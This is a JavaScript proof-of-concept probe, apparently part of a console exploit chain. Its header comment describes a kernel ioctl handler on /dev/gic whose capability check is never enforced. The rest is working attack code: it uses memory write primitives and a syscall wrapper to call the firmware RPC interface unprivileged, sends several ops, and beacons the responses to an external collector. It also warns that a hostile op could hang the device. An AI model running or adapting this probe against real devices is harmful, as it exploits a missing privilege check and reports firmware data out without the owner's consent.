// probe440 — /dev/gic firmware RPC, unprivileged (cap62 computed, never enforced).
//
// Handler 0x80cdd680:
//   rdx = ioctl arg { u64 buf; u32 op; u32 rc }
//   copyin 0x470 bytes from buf -> stack
//   stack[0..1] = 1; stack[4..0xd] = 10 bytes from the caller's cred
//   edi = 0x10000 if cred[0x58]>>60 == 4 else 0    (never branched on)
//   esi = arg.op; rdx = stack; call 0x8076f4f0      (SBL/GIC firmware RPC)
//   on success copyout 0x470 response; arg.rc = status
//
// This probe opens /dev/gic and sends ops 0,1,2,3,0x10 with a zeroed/marked
// request, beacons the status and the first bytes of the firmware response.
// Read-only exploration; unknown ops may return errors, and a hostile op could
// hang the console (reboot clears it).
//
// Rounds: 0 open | 1 op0 | 2 op1 | 3 op2 | 4 op3 | 5 op0x10
const SYS = { open: 5, ioctl: 54 };
const OPS = [0, 1, 2, 3, 0x10];
let path = 0, req = 0, arg = 0, fd = -1;
let rc = [], out = [];
function poc_prepare() {
  const s = '/dev/gic'; path = malloc(16);
  for (let i = 0; i < s.length; i++) write8(path + i, s.charCodeAt(i)); write8(path + s.length, 0);
  req = malloc(0x470);
  arg = malloc(16);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function buildOp(op) {
  for (let i = 0; i < 0x470; i++) write8(req + i, 0);
  // marker at +0x100; leave +0..+0xf alone (kernel patches +0 and +4..+0xd)
  for (let i = 0; i < 0x20; i++) write8(req + 0x100 + i, 0x41 + (i & 0xf));
  write64(arg + 0, BigInt(req));
  write32(arg + 8, op);
  write32(arg + 0xc, 0xffffffff);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.open, address: t.syscall_wrapper, args: [path, 2], tag: 'open' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  const op = OPS[R - 1];
  buildOp(op);
  return [
    { rax: SYS.ioctl, address: t.syscall_wrapper, args: [fd, 0xc0104701, arg], tag: 'gic' + op.toString(16) },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  const op = OPS[R - 1];
  const iret = n(v[1]);
  let rcv = -2, hex = '';
  try { rcv = read_uint32(read_memory(arg + 0xc, 4, 's'), 0); } catch (x) {}
  try { hex = hex_bytes(read_memory(req, 0x40, 'GIC')); } catch (x) { hex = 'read=err'; }
  rc[R - 1] = rcv; out[R - 1] = hex;
  beacon('P440O' + op.toString(16), `ioctl=${iret}|rc=0x${(rcv >>> 0).toString(16)}|req=${hex}`);
  return false;
}
function poc_finish() {
  beacon('P440', `fd=${fd}|` + OPS.map((op, i) => `op${op.toString(16)}=${rc[i]}/` + (out[i] || '')).join('|'));
}
